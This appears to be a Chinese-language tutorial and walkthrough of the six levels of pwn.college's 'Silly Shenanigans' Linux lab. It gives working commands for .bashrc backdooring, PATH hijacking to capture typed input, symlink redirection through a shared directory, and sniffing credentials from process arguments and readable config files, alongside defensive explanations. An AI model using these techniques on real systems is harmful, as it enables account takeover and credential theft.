# 靶场模块 15：Silly Shenanigans（Linux 多用户配置陷阱与安全机制演练）

> 📍 **当前位置**：[首页](../../README.md) › [🧭 通关向导](../../LEARNING-PATH.md) › [阶段 0](../README.md) › [0.3 Linux 命令行实操（Linux Luminarium）](./README.md) › 第 18 / 20 课

> | 项目 | 内容 |
> | :--- | :--- |
> | **所属阶段** | [阶段 0：通用打底——Python、计算机通识与 Linux](../README.md) |
> | **所属课程** | [0.3 Linux 命令行实操 — pwn.college Linux Luminarium](./README.md)（第 18 / 20 课） |
> | **原视频 / 课程链接** | [Linux Luminarium Dojo Module 15: Silly Shenanigans（在线靶场模块）](https://pwn.college/linux-luminarium/shenanigans/) |
> | **官方参考资料** | [pwn.college Linux Luminarium 总入口](https://pwn.college/linux-luminarium/) ｜ Linux 手册页 `man 1 bash`、`man 1 ln`、`man 1 ps`、`man 5 proc`、`man 1 chmod` |
> | **前置知识** | 已完成前序模块（特别是 [第 03 课：Symbolic Links](./03-video-linux-luminarium-3-symbolic-links.md)、[模块 9：Processes and Jobs](./12-dojo-processes-and-jobs.md)、[模块 11：Perceiving Permissions](./14-dojo-perceiving-permissions.md)、[模块 13：Terminal Multiplexing](./16-dojo-terminal-multiplexing.md) 与 [模块 14：Pondering PATH](./17-dojo-pondering-path.md)） |
> | **资料溯源** | 基于 pwn.college Linux Luminarium 官方模块《Silly Shenanigans》全部 6 个实操关卡正文与设计脉络，结合 Linux Shell 初始化机制、目录与 inode 权限解耦、符号链接解析、`/proc` 进程可见性及 `umask` 默认权限原则系统编写 |

---

## 本节学习目标

学完并亲手在 `pwn.college` 沙盒靶场中完成本模块的全部 6 个关卡后，你将能够：

1. 说清 Bash 启动时自动读取并执行 `~/.bashrc` 的生命周期，理解为什么错误放开启动脚本的写权限会导致任意命令在目标账号登录时自动触发，以及如何安全排查启动配置。
2. 综合运用 `PATH` 搜索优先级、可执行权限（`chmod`）与标准输入输出，在沙盒靶场中理解命令查找顺序对程序行为的决定性影响，掌握安全限定命令路径的工程实践。
3. 从 Linux 文件系统的**目录项（dentry）与索引节点（inode）解耦**角度，彻底解释为什么“对文件没有写权限，却依然能在全局可写的父目录中删除或替换该文件”，并掌握**粘滞位（Sticky Bit）**与内核 **`fs.protected_symlinks`** 对符号链接重定向风险的防护原理。
4. 理解 Linux 进程表（`/proc/<pid>/cmdline`）默认对同机所有本地用户可见的特性，解释为什么绝不能通过命令行参数传递敏感凭据，并能结合 `umask` 说明配置文件权限收紧（`chmod 600` / `chmod 700`）的必要性。

---

## 核心英文术语对照表

> [!NOTE]
> 本模块是前面十余个 Linux 基础模块（用户、权限、变量、路径、进程、软链接、多终端）的首次大型“综合串讲”。下表梳理了本课涉及的 12 个核心安全与系统术语。

| 英文术语 | 中文含义 | 本课核心理解 |
| :--- | :--- | :--- |
| **Startup Script (`.bashrc`)** | Shell 启动脚本 | 交互式 Bash 启动时自动读取执行的配置文件（位于 `~/.bashrc`），用于初始化环境变量、别名与提示符 |
| **Persistence** | 持久化机制 | 让某条配置或程序在用户后续每次重新登录或重启终端时都能持续自动生效的机制，常以启动脚本为载体 |
| **`PATH` Precedence** | `PATH` 查找优先级 | Shell 按冒号分隔顺序从左到右扫描 `$PATH` 中的目录，命中第一个同名可执行文件即停止搜索 |
| **World-Writable** | 全局可写 | 文件或目录权限中“其他用户（others）”位包含 `w`（如 `drwxrwxrwx` 或 `chmod a+w`），任何本地用户均可修改 |
| **Directory Entry (dentry)** | 目录项 | 目录内部存储的“文件名 → inode 编号”映射条目；新增、删除、重命名文件实质上是修改父目录的目录项 |
| **Inode (Index Node)** | 索引节点 | 文件系统里真正保存文件元数据（属主、权限、大小）与数据块指针的结构，与“文件名”彼此分离 |
| **Sticky Bit** | 粘滞位 | 目录上的特殊权限位（`chmod +t`，`ls -ld` 末尾显示 `t`），限制目录内文件只能由文件属主、目录属主或 `root` 删除/改名 |
| **Symbolic Link (Symlink)** | 符号链接（软链接） | 保存另一条目标路径文本的特殊文件（`ln -s` 创建）；程序读写软链接时，内核默认透明跟随至目标文件 |
| **`fs.protected_symlinks`** | 内核符号链接防护参数 | 现代 Linux 内核（`/proc/sys/fs/protected_symlinks`）提供的保护开关，在粘滞位全局可写目录中阻止跟随他人创建的软链接 |
| **`/proc/<pid>/cmdline`** | 进程命令行虚拟文件 | 内核通过 procfs 暴露的进程启动参数列表（以空字节 `\0` 分隔），默认全系统用户可读，是 `ps aux` 的数据来源 |
| **World-Readable** | 全局可读 | 文件权限中“其他用户”位包含 `r`（如默认的 `644` `-rw-r--r--`），同机任意本地账号均可直接读取内容 |
| **`umask` & Least Privilege** | 默认权限掩码与最小权限原则 | `umask` 决定新建文件/目录的默认权限上限；最小权限原则要求只授予完成任务所需的最低读写权限（如敏感配置设为 `600`） |

---

## 一、模块全景：通过“配置误区”看透 Linux 内核规则

在 pwn.college 的 **Silly Shenanigans** 模块开篇，官方写下了这样一句非常耐人寻味的教学理念：

> *“This module will deepen your knowledge of Linux through some shenanigans. Understanding how features of a system impact its security is a great way to understand its inner workings.”*
> （本模块将通过一系列有趣的系统互动深化你对 Linux 的理解。搞懂系统特性如何影响安全性，是看透操作系统底层工作原理的绝佳途径。）

在前面的模块里，我们像拆零件一样，分别学过用户账号（Untangling Users）、文件权限（Perceiving Permissions）、命令拼接（Chaining Commands）、符号链接（Symbolic Links）、进程查看（Processes and Jobs）和环境变量 `PATH`（Pondering PATH）。而在 **Silly Shenanigans** 中，靶场把这些零件全部组装到了同一台多用户 Linux 沙盒机器里：

- 你操作的是普通练习账号 **`hacker`**；
- 机器里同时存在一个模拟测试账号 **`zardus`**（家目录 `/home/zardus`），靶场提供了模拟脚本 **`/challenge/victim`**——每当你运行 `/challenge/victim`，沙盒就会模拟 `zardus` 登录系统并执行预设日常操作；
- 全部 **6 个关卡** 构成了一条层层递进的“加固 → 发现新配置盲区 → 再加固”教学主线：每过一关，`zardus` 都会修补上一关的配置疏漏，但又在新的细节上暴露出另一类经典的 Linux 系统机制！

```mermaid
flowchart TD
    M["模块 15：Silly Shenanigans 6 关机制演进全景"] --> G1["阶段一：Shell 启动与命令解析链"]
    M --> G2["阶段二：目录权限与符号链接机制"]
    M --> G3["阶段三：进程可见性与默认读取权限"]

    G1 --> L1["第 1 关：Bashrc Backdoor（.bashrc 自动执行机制）"]
    L1 --> L2["第 2 关：Sniffing Input（.bashrc 修改 PATH 改变命令解析）"]

    G2 --> L3["第 3 关：Overshared Directories（全局可写目录绕过文件只读）"]
    L3 --> L4["第 4 关：Tricky Linking（共享目录软链接重定向写入目标）"]

    G3 --> L5["第 5 关：Sniffing Process Arguments（ps 与 /proc 暴露命令行参数）"]
    L5 --> L6["第 6 关：Snooping on Configurations（默认 644 权限暴露配置文件凭据）"]
```

把这 6 关的底层原理吃透，你不仅能顺利通关靶场，更重要的是会在脑海里建立起一张完整的 **Linux 多用户安全心智模型**——以后不管是做程序逆向分析、排查服务器故障，还是部署自己的开发机，都能一眼识别出潜在的风险点。

---

## 二、Shell 启动脚本与 `PATH` 解析链（关卡 1–2）

### 2.1 关卡 1：`Bashrc Backdoor`——`.bashrc` 的自动执行与持久化原理

每当你打开一个新的交互式 Bash 终端（或者以登录方式启动 Bash 会话），Shell 并不会直接干巴巴地弹出 `$` 提示符，而是会自动在当前用户的家目录下寻找并按顺序逐行执行启动脚本 **`~/.bashrc`**（以及登录 Shell 下的 `~/.bash_profile` / `~/.profile`，后者通常会再去 `source ~/.bashrc`）。

正常情况下，我们在 `~/.bashrc` 里写的是：
- `export PATH=...`（补充自定义工具目录）
- `alias ll='ls -la'`（定义快捷命令别名）
- `PS1=...`（美化终端提示符）

但从本质上看，**`.bashrc` 就是一个普通的 Shell 脚本**——你写在里面的任何合法命令，都会在对应用户每次启动 Shell 时，**以该用户自己的身份与权限**被无声地自动执行。

在 **第 1 关 `Bashrc Backdoor`** 的靶场设定中：
- 模拟账号 `zardus` 拥有读取 `/flag` 的权限；
- 你的练习账号 `hacker` 恰好对 `/home/zardus/.bashrc` 拥有**写权限**（模拟了多用户环境下敏感启动文件权限配置过宽的典型失误）；
- 随时运行 `/challenge/victim` 即可触发 `zardus` 登录。

验证和完成本关的思路非常直接：先检查文件权限，再向 `/home/zardus/.bashrc` 的**末尾追加**一行读取 `/flag` 的命令，最后启动 `/challenge/victim` 观察效果：

```bash
# 1. 先检查 /home/zardus/.bashrc 的当前权限，确认 hacker 确实拥有写权限
ls -l /home/zardus/.bashrc

# 2. 使用追加重定向 >>（切勿用单大于号 >！）在启动脚本末尾添加一行命令
echo 'cat /flag' >> /home/zardus/.bashrc

# 3. 检查末尾几行，确认刚刚追加的命令已经正确写入
tail -n 5 /home/zardus/.bashrc

# 4. 运行靶场提供的模拟脚本，触发 zardus 登录并加载其 .bashrc
/challenge/victim
```

典型终端输出示意：

```text
hacker@dojo:~$ ls -l /home/zardus/.bashrc
-rw-rw-rw- 1 zardus zardus 3771 Jun  6 13:10 /home/zardus/.bashrc
hacker@dojo:~$ echo 'cat /flag' >> /home/zardus/.bashrc
hacker@dojo:~$ /challenge/victim
...（模拟 zardus 登录并执行启动脚本）...
pwn.college{...}
```

官方在关卡提示里还教了一个非常实用的 **Privileged Mode（特权调试模式）**技巧：如果你在靶场调试脚本时想亲眼看看 `zardus` 登录后的真实环境，可以在开启 Privileged Mode 后运行：

```bash
# 仅在靶场 Privileged 调试模式下使用：以完整登录会话的方式切换到 zardus 观察环境
sudo su --login zardus
```

### 2.2 关卡 2：`Sniffing Input`——结合 `.bashrc` 与 `PATH` 优先级拦截命令输入

在 **第 2 关 `Sniffing Input`** 中，场景升级了一步：
- `zardus` 登录后不再把 flag 留在可读文件 `/flag` 里等待 `cat`；
- 相反，他登录后会主动运行一个名为 **`flag_checker`** 的命令，并亲手在终端里把 flag 输入进去等待程序校验；
- 你依然拥有 `/home/zardus/.bashrc` 的写权限。

还记得上一课 [模块 14：Pondering PATH](./17-dojo-pondering-path.md) 学过的核心机制吗？当 `zardus` 在终端敲下不带绝对路径的 `flag_checker` 时，Bash 会按照 `$PATH` 环境变量从左到右逐个目录查找可执行文件，**只要在靠前的目录里先找到同名可执行文件，就会立刻执行它，根本不会再去访问系统原本的 `/usr/bin/flag_checker`**！

不过官方在 HINT 中特别给出了一个关键约束：
> `zardus` 很谨慎，他在输入之前会核对程序是否输出了预期提示语 **`Type the flag`**！如果你的替代脚本什么都不打印或者提示语拼错了，`zardus` 就会察觉异常并中止输入。

因此，我们需要完成一套“三步联动”的实验验证：

1. **在 `zardus` 可以进入的公共目录（如 `/tmp/mybin`）中编写同名脚本 `flag_checker`**：
   - 第一步：打印 `Type the flag` 满足交互协议；
   - 第二步：用无参数的 `cat`（或 `read` + `echo`）将 `zardus` 输入的标准输入原样回显出来（甚至可同时通过 `tee` 保存到 `/tmp/captured.txt` 防止刷屏错过）。
2. **赋予目录与脚本全局可读可执行权限（`chmod a+rx`）**：因为真正执行它的是 `zardus`，不是 `hacker`！
3. **在 `/home/zardus/.bashrc` 末尾将 `/tmp/mybin` 插入 `$PATH` 最前端**，再触发 `/challenge/victim`。

完整可运行的命令与脚本如下：

```bash
# 1. 在 /tmp 下创建自定义命令目录，并确保所有用户都可进入（x）和读取（r）
mkdir -p /tmp/mybin
chmod a+rx /tmp/mybin

# 2. 编写同名包装脚本 /tmp/mybin/flag_checker
cat << 'EOF' > /tmp/mybin/flag_checker
#!/bin/bash
# 先打印 zardus 期望看到的交互提示语，避免触发校验中止
echo "Type the flag"
# 读取标准输入的一行内容并直接输出（也可使用无参数的 cat 直接透传 stdin）
read -r user_input
echo "Captured input: ${user_input}"
EOF

# 3. 务必赋予所有用户可读可执行权限（对于脚本，执行需要同时具备 r 和 x 权限！）
chmod a+rx /tmp/mybin/flag_checker

# 4. 在 zardus 的 .bashrc 末尾前置修改 PATH，让 /tmp/mybin 优先级高于系统目录
echo 'export PATH="/tmp/mybin:$PATH"' >> /home/zardus/.bashrc

# 5. 运行模拟脚本观察结果
/challenge/victim
```

典型终端输出示意：

```text
hacker@dojo:~$ /challenge/victim
...
Type the flag
Captured input: pwn.college{...}
```

> [!WARNING]
> **避坑指南：前两关最容易踩的 3 个隐形大坑**
> 1. **误用 `>` 覆盖 `.bashrc`**：`/home/zardus/.bashrc` 里原本包含大量 Shell 初始化配置，如果手滑把 `>>`（追加）写成 `>`（清空重写），可能会破坏模拟环境的提示符或环境变量导致校验异常。如果已经误覆盖，可在靶场界面重启实例恢复初始环境。
> 2. **脚本放在 `/home/hacker` 下却忘记检查父目录权限**：即使脚本本身设置了 `chmod +x`，但如果 `/home/hacker` 目录本身对其他用户没有 `x`（通行）权限，`zardus` 依然无法进入该目录执行脚本！把实验脚本放在 `/tmp/mybin` 下并显式执行 `chmod a+rx` 是最稳妥的做法。
> 3. **解释型脚本必须同时具备 `r` 和 `x` 权限**：二进制 ELF 文件只需要 `x` 权限就能由内核加载，但带有 `#!/bin/bash` 的 Shell 脚本需要由 `/bin/bash` **打开并读取**文本内容再逐行解释，因此必须同时具备读权限（`r`）和执行权限（`x`），用 `chmod a+rx` 一步到位最省心。

---

> [!TIP]
> **逆向视角衔接（一）：启动项持久化审计与 Wrapper 脚本动态观测**
> 1. **恶意软件分析中的持久化排查**：在分析 Linux 恶意样本或做应急响应时，审计 `~/.bashrc`、`~/.profile`、`/etc/profile` 以及 `/etc/bash.bashrc` 是必查清单的第一梯队——任何悄悄追加在末尾的异常 `export`、`alias` 或后台拉起命令都是持久化驻留的铁证。
> 2. **逆向闭源程序时的 `PATH` Wrapper 观测法**：当你拿到一个黑盒二进制程序或混淆脚本，想知道它在运行期间偷偷调用了哪些外部命令行工具（比如 `curl`、`openssl`、`gpg`）以及传了什么参数时，可以像本关这样在临时目录放一个同名的 **Wrapper 包装脚本**（记录 `"$@"` 参数和 stdin 后再转发给真实的 `/usr/bin/<cmd>`），再通过 `PATH="/tmp/wrap:$PATH" ./target_bin` 运行目标程序——无需修改一行二进制代码就能把所有外部调用记录得清清楚楚！

---

## 三、目录权限与符号链接重定向机制（关卡 3–4）

### 3.1 关卡 3：`Overshared Directories`——为什么只读文件会被别人删改？

进入 **第 3 关 `Overshared Directories`**，`zardus` 意识到了前两关的失误：他收回了 `/home/zardus/.bashrc` 的全局写权限，现在该文件的权限变成了标准的 `-rw-r--r--`（属主 `zardus`，`hacker` 只能读、不能写）。

然而，为了让同机协作更方便，`zardus` 把**整个家目录**设成了全局可写：

```bash
zardus@dojo:~$ chmod a+w /home/zardus
```

很多 Linux 初学者会觉得：“只要 `.bashrc` 本身是 `-rw-r--r--`，别人改不了它，目录给 `a+w` 应该没事吧？”

**大错特错！** 官方特意举了一个令人震撼的反直觉演示：

```bash
# zardus 创建全局可写协作目录并写入只读保护的 todo-list
zardus@dojo:~$ mkdir /tmp/collab
zardus@dojo:~$ chmod a+w /tmp/collab
zardus@dojo:~$ echo "do pwn.college" > /tmp/collab/todo-list

# 切换到 hacker：明明对 todo-list 没有任何写权限，却可以删掉并重建同名文件！
hacker@dojo:~$ ls -l /tmp/collab/todo-list
-rw-r--r-- 1 zardus zardus 15 Jun  6 13:12 /tmp/collab/todo-list
hacker@dojo:~$ rm /tmp/collab/todo-list
rm: remove write-protected regular file '/tmp/collab/todo-list'? y
hacker@dojo:~$ echo "send hacker money" > /tmp/collab/todo-list
hacker@dojo:~$ ls -l /tmp/collab/todo-list
-rw-r--r-- 1 hacker hacker 18 Jun  6 13:12 /tmp/collab/todo-list
```

这背后藏着 Linux 文件系统最核心的设计哲学之一——**“目录项（dentry）与索引节点（inode）分离”**：

```text
+---------------------------------------------------+
| 目录 /home/zardus  (权限: drwxrwxrwx —— 全员可写!) |
| ------------------------------------------------- |
| 目录本质上是一张“文件名 -> inode 编号”的映射表：    |
|                                                   |
|   ".bashrc"   ------------------> [ inode #4821 ] |
|   ".profile"  ------------------> [ inode #4822 ] |
|   ...                                             |
+---------------------------------------------------+
                         |
                         v
       +---------------------------------------+
       | 文件数据节点 [ inode #4821 ]           |
       | 属主: zardus | 权限: -rw-r--r--       |
       | 数据内容: "# original .bashrc ..."    |
       +---------------------------------------+

【关键判定规则】
1. 修改文件内容（echo >> .bashrc） ---> 检查 inode #4821 的 w 权限 ---> 拒绝 (Permission denied)
2. 删除/重命名/新建文件名（rm / mv）---> 检查父目录 /home/zardus 的 w+x 权限 ---> 允许!
```

看懂上面这张图，你就彻底豁然开朗了：
- 当你尝试直接往 `.bashrc` 里追加内容时，内核检查的是 **inode #4821** 的写权限，于是拒绝了你；
- 但当你执行 `rm` 或 `mv` 把 `.bashrc` 移走，再创建一个**全新的同名文件 `.bashrc`** 时，你根本没有触碰原 inode #4821 的数据块，你修改的只是**父目录 `/home/zardus` 里的目录项列表**！因为 `/home/zardus` 拥有全局写权限（且没有设置粘滞位），Linux 内核会直接放行！

因此，在本关中我们最稳妥的做法是**保留原 `.bashrc` 内容并替换成一个属于 `hacker` 的新文件**（避免破坏 Shell 初始化）：

```bash
# 1. 查看 /home/zardus 目录本身及 .bashrc 的权限差异
ls -ld /home/zardus
ls -l /home/zardus/.bashrc

# 2. 先将原 .bashrc 复制到临时文件，再把原文件重命名移走（依赖父目录的 w 权限）
cp /home/zardus/.bashrc /tmp/zardus_bashrc_copy
mv /home/zardus/.bashrc /home/zardus/.bashrc.bak

# 3. 用副本重建 /home/zardus/.bashrc（此时新文件属主变为 hacker，完全可写！）
cp /tmp/zardus_bashrc_copy /home/zardus/.bashrc

# 4. 在新的 .bashrc 末尾追加命令，确保 zardus 拥有读取权限
echo 'cat /flag' >> /home/zardus/.bashrc
chmod a+r /home/zardus/.bashrc

# 5. 运行模拟脚本验证效果
/challenge/victim
```

> **如何从根本上修复这类共享目录风险？**
> 1. 个人家目录绝不应设置 `chmod a+w`，甚至建议设为 `chmod 700 /home/<user>` 仅允许自己进入；
> 2. 如果确实需要像 `/tmp` 那样供多用户共同存放文件的共享目录，必须同时启用**粘滞位（Sticky Bit）**：`chmod +t /path/to/shared_dir`（即 `1777`，权限末尾显示为 `drwxrwxrwt`）。一旦启用了粘滞位，即便所有人都对目录有写权限，**也只有文件属主、目录属主或 `root` 才能删除或重命名目录里的文件**！你可以随时在终端运行 `ls -ld /tmp` 亲自验证：
> ```text
> drwxrwxrwt 19 root root 4096 Dec  5 03:02 /tmp
> ```

### 3.2 关卡 4：`Tricky Linking`——共享目录与符号链接的两阶段写入重定向

来到 **第 4 关 `Tricky Linking`**，`zardus` 吸取教训，把 `/home/zardus` 的权限彻底收回了——现在你既不能直接写 `/home/zardus/.bashrc`，也不能在 `/home/zardus` 目录里增删文件。

但是，`zardus` 依然在 **`/tmp/collab`** 维护了一个全局可写的协作目录（`chmod a+w /tmp/collab`，且未设置粘滞位）。每次执行 `/challenge/victim` 时，`zardus` 会把自己常用的命令（其中包括 `cat /flag`）追加记录到共享目录里的文本文件 **`/tmp/collab/evil-commands.txt`** 中。

细想一下这里潜藏的逻辑链条：
1. 你对 `/home/zardus/.bashrc` **没有**写权限，但是 **`zardus` 本人有写权限**；
2. 你对 `/tmp/collab` 目录有写权限，因此可以删掉原来的普通文件 `/tmp/collab/evil-commands.txt`，并在原位置创建一个指向 `/home/zardus/.bashrc` 的**符号链接（Symbolic Link）**（回忆 [第 03 课：Symbolic Links](./03-video-linux-luminarium-3-symbolic-links.md)！）；
3. 当 `zardus` 下一次以自己的身份执行写入操作（例如 `echo "cat /flag" >> /tmp/collab/evil-commands.txt`）时，Linux 内核在打开路径时会自动**跟随符号链接**，把写入操作透明重定向到 `/home/zardus/.bashrc`——由于这次写入是由 `zardus` 进程发起的，内核权限校验完全通过！
4. 紧接着，当 **`/challenge/victim` 第二次运行**时，`zardus` 重新登录，Shell 自动加载刚刚被写入了 `cat /flag` 的 `/home/zardus/.bashrc`，顺利打印出 flag！

下面这张时序图清晰展示了这个精妙的**两阶段联动流程**：

```mermaid
sequenceDiagram
    actor H as "练习账号 hacker"
    participant Collab as "共享目录 /tmp/collab"
    participant Victim as "模拟账号 zardus"
    participant RC as "/home/zardus/.bashrc"

    H->>Collab: "1. 删除原文件并创建软链接 evil-commands.txt -> /home/zardus/.bashrc"
    H->>Victim: "2. 第一次运行 /challenge/victim"
    Victim->>Collab: "3. 以 zardus 权限向 /tmp/collab/evil-commands.txt 追加命令"
    Collab-->>RC: "4. 内核透明跟随软链接，将命令写入 /home/zardus/.bashrc"
    H->>Victim: "5. 第二次运行 /challenge/victim"
    Victim->>RC: "6. zardus 登录启动 Shell，自动加载并执行 .bashrc"
    RC-->>H: "7. cat /flag 执行生效，终端输出 pwn.college{...}"
```

对应的终端操作非常简洁（请先用 `ls -la /tmp/collab` 核对当前关卡中的确切文件名，通常为 `evil-commands.txt`）：

```bash
# 1. 检查共享目录权限与现有文件
ls -ld /tmp/collab
ls -la /tmp/collab

# 2. 移除原有普通文件（若已存在），并在原位建立指向 zardus 启动脚本的符号链接
rm -f /tmp/collab/evil-commands.txt
ln -s /home/zardus/.bashrc /tmp/collab/evil-commands.txt

# 3. 验证软链接指向是否正确
ls -l /tmp/collab/evil-commands.txt

# 4. 第一次运行 /challenge/victim：借由 zardus 自身权限将命令重定向写入 .bashrc
/challenge/victim

# 5. 第二次运行 /challenge/victim：zardus 登录加载更新后的 .bashrc，输出 flag
/challenge/victim
```

典型终端输出示意：

```text
hacker@dojo:~$ ls -l /tmp/collab/evil-commands.txt
lrwxrwxrwx 1 hacker hacker 20 Jun  6 13:20 /tmp/collab/evil-commands.txt -> /home/zardus/.bashrc
hacker@dojo:~$ /challenge/victim
...（第一阶段：zardus 向 evil-commands.txt 追加记录，实际落盘至 .bashrc）...
hacker@dojo:~$ /challenge/victim
...（第二阶段：zardus 再次登录触发 .bashrc 执行）...
pwn.college{...}
```

> **现代 Linux 内核是如何防御符号链接重定向问题的？**
> 这个问题在 Unix 历史上非常经典，因此现代 Linux 内核引入了一项专门的内核安全参数 **`fs.protected_symlinks`**（你可以用 `sysctl fs.protected_symlinks` 或 `cat /proc/sys/fs/protected_symlinks` 查看，现代 Ubuntu/Debian 默认值为 `1`）。
> 当 `fs.protected_symlinks = 1` 时，在**带有粘滞位（Sticky Bit）的全局可写目录**（如 `/tmp`）中，如果符号链接的创建者与当前试图跟随它的进程属主不同、且与目录属主也不同，内核就会直接拒绝跟随该符号链接并报错 `Permission denied`！注意它的触发前提是**目录本身同时具有粘滞位**——而本关中的 `/tmp/collab` 恰好既全局可写又**忘记设置粘滞位**，才让软链接跟随畅通无阻。

> [!TIP]
> **逆向视角衔接（二）：二进制漏洞审计中的 `O_NOFOLLOW` 与 TOCTOU 竞态**
> 在审计 Linux 特权程序（如 SUID 二进制、后台 root 守护进程或自动化维护脚本）时，**在可预测路径的共享目录中读写临时文件**（例如固定打开 `/tmp/app.log`）是最经典的漏洞模式之一：
> - 当你在 IDA Pro / Ghidra 反编译一个高权限二进制程序时，如果看到它调用 `open("/tmp/fixed_name", O_WRONLY | O_CREAT | O_APPEND, 0644)` 却**没有传入 `O_NOFOLLOW` 标志**，或者先 `lstat()` 检查不是软链接再 `open()` 打开（中间存在时间窗口，称为 **TOCTOU：Time-of-Check to Time-of-Use 竞态条件**），这就立刻拉响了高危安全警报！
> - 安全的 C/Python 编程实践应当使用 `mkstemp()` / Python `tempfile.NamedTemporaryFile()` 创建权限为 `600` 的随机私有临时文件，并在必要时搭配 `O_NOFOLLOW` 标志拒绝跟随符号链接。

---

## 四、进程表可见性与配置文件默认权限（关卡 5–6）

### 4.1 关卡 5：`Sniffing Process Arguments`——为什么命令行参数是“全系统广播”？

经历了前 4 关的教训后，`zardus` 彻底锁死了家目录权限，也不再使用全局可写共享目录。但在 **第 5 关 `Sniffing Process Arguments`** 中，他踩进了无数开发者日常都会犯的一个极其隐蔽的坑：**在命令行参数里直接传入敏感凭据（例如密码、密钥或 Token）**！

在 Linux 系统中，内核通过虚拟文件系统 **`/proc`** 向用户态公开所有运行中进程的状态信息：
- 每个正在运行的进程都有一个专属目录 `/proc/<PID>/`；
- 其中 **`/proc/<PID>/cmdline`** 保存了该进程启动时的完整命令行参数数组（C 语言 `main(int argc, char *argv[])` 中的全部 `argv` 字符串，以 `\0` 分隔）；
- **在 Linux 默认配置下（未挂载 `hidepid=2` 选项），`/proc/<PID>/cmdline` 的权限是 `-r--r--r--`（全局可读）！**

这意味着：哪怕进程是 `zardus` 甚至 `root` 启动的，只要它还存活哪怕几十毫秒，同机上的任何普通用户只要运行 `ps aux`、`ps -ef` 或直接读取 `/proc/<PID>/cmdline`，就能把命令行里的所有参数看得一清二楚！

| 传递机密的方式 | 同机其他普通用户是否可见？ | 底层原因与安全建议 |
| :--- | :---: | :--- |
| **命令行参数**（如 `cmd --key SECRET`） | **是（明文暴露）** | `/proc/<PID>/cmdline` 默认全局可读，且容易残留在 `~/.bash_history` 中；**严禁用于传递敏感凭据** |
| **进程环境变量**（由程序内部通过 `getenv()` 读取） | **否（默认隔离）** | `/proc/<PID>/environ` 默认权限为 `-r--------`（`400`），仅进程属主与 `root` 可读（但注意：如果在命令行写 `cmd --key "$SECRET"`，Shell 会先展开变量再塞进 `argv`，依然会暴露！） |
| **标准输入（stdin）或 `chmod 600` 配置文件** | **否（推荐做法）** | 数据通过管道或受保护文件描述符传入，不出现在进程参数表中，是业界标准做法 |

在靶场中，由于 `zardus` 的目标命令可能执行完很快就会退出（瞬时进程），你只手动敲一次 `ps aux` 往往很难刚好赶上它运行的那一瞬间。因此，你需要用一条 **Bash 持续轮询循环** 守株待兔，并结合你在 [模块 13：Terminal Multiplexing](./16-dojo-terminal-multiplexing.md) 学到的多窗口/分屏（如 `tmux` 或开启两个终端标签页）来配合观察：

```bash
# 【终端 A】：持续高频轮询进程表，筛选与 zardus 相关的命令行并去重记录
# 注意：使用 grep -v grep 排除掉 grep 进程自己，避免满屏假阳性干扰
while true; do
    ps aux | grep -E "zardus|flag" | grep -v "grep"
done
```

如果你只想保留不重复的抓拍结果以便仔细阅读，还可以把输出重定向到临时文件并定时查看（按 `Ctrl+C` 结束循环）：

```bash
# 更清爽的进阶写法：先持续把含 zardus 的进程行追加写入日志，稍后统一 sort -u 去重查看
while true; do
    ps -ef | grep "[z]ardus" >> /tmp/proc_watch.log
done
```

> 留意上面的正则小技巧 `grep "[z]ardus"`：字符组 `[z]ardus` 只匹配文本 `zardus`，而它自身的进程命令行里写的是字面量 `[z]ardus`，不会匹配到自己，于是连 `| grep -v grep` 都省掉了！

接着，在 **【终端 B】** 中触发 `/challenge/victim`（如果本关进程已经在后台定时运行，则在终端 A 静待几秒即可），终端 A 就会捕获到类似下面的命令行输出：

```text
zardus    1248  0.0  0.1  ...  <目标命令> <包含敏感参数/口令的命令行内容>
```

拿到命令行中暴露出的凭据（例如密码或密钥）后，再依照关卡说明使用它（如切换用户 `su zardus` 或调用指定取 flag 命令）即可读取 `pwn.college{...}`。

### 4.2 关卡 6：`Snooping on Configurations`——默认 `644` 权限导致的配置文件泄密

到了最后一关 **第 6 关 `Snooping on Configurations`**，`zardus` 终于学到了上一关的教训，不再直接硬敲凭据，而是决定把 API 密钥 **`FLAG_GETTER_API_KEY`** 存放在自己的配置文件 `/home/zardus/.bashrc` 中，方便调用取 flag 工具 `flag_getter`：

```bash
# zardus 在自己家目录的 .bashrc 里写入了环境变量配置（默认权限通常为 644）
export FLAG_GETTER_API_KEY=sk-...
```

听起来很规范对吧？但这里藏着 Linux 系统里最普遍、最容易被忽视的默认行为——**`umask` 带来的默认全局可读权限（World-Readable）**！

在绝大多数 Linux 发行版中，新建用户的默认 `umask` 是 `0022`（或 `0002`）：
- 新建普通文件的默认权限 = `666 - 022 = 644`（`-rw-r--r--`）；
- 新建目录的默认权限 = `777 - 022 = 755`（`drwxr-xr-x`）。

这意味着：**只要 `zardus` 没有手动把 `/home/zardus` 收紧为 `700` 或把 `~/.bashrc` 收紧为 `600`，同机上的任意低权限用户（如 `hacker`）都可以直接翻看他的家目录并读取他的配置文件！**

不仅如此，即便在 `~/.bashrc` 里保存了 `FLAG_GETTER_API_KEY`，如果 `zardus` 随后在命令行敲 `flag_getter --key "$FLAG_GETTER_API_KEY"`，Bash 在启动 `flag_getter` 之前会把 `$FLAG_GETTER_API_KEY` 展开成明文值放进 `argv[]`，依然会叠加第 5 关的进程参数泄露风险！

本关的排查与验证步骤如下：

```bash
# 1. 检查 /home/zardus 目录下的所有隐藏文件（含以点开头的配置文件）及其权限
ls -la /home/zardus

# 2. 直接查看全局可读的 /home/zardus/.bashrc（或使用 grep 精准检索关键词）
cat /home/zardus/.bashrc
# 也可以快速筛选包含 KEY 或 API 的配置行：
grep -iE "key|api|flag|token" /home/zardus/.bashrc

# 3. 使用查看到的 API Key，以 hacker 身份直接调用 flag_getter 获取 flag
flag_getter --key <此处替换为从配置文件读出的实际 Key>
```

典型终端输出示意：

```text
hacker@dojo:~$ grep -i "FLAG_GETTER" /home/zardus/.bashrc
export FLAG_GETTER_API_KEY=sk-...
hacker@dojo:~$ flag_getter --key sk-...
Do you want me to print the key (y/n)? y
pwn.college{...}
```

> [!WARNING]
> **避坑指南：现实开发中保管密钥的 3 条铁律**
> 1. **敏感配置文件一律收紧为 `chmod 600`**：无论是存有 API Key 的 `.env`、`.bashrc`、`.netrc`，还是云厂商凭证 `~/.aws/credentials` 与 SSH 私钥 `~/.ssh/id_ed25519`，创建后必须第一时间执行 `chmod 600 <文件>`（SSH 客户端甚至会直接拒绝加载权限大于 `600` 的私钥文件！）。
> 2. **家目录权限按需收紧为 `chmod 700 ~`**：Ubuntu 21.04 及之后的现代发行版已经将新创建用户的家目录默认权限从历史上的 `755` 改为了 `750` 甚至 `700`，正是为了从源头杜绝跨用户翻看隐藏配置文件。
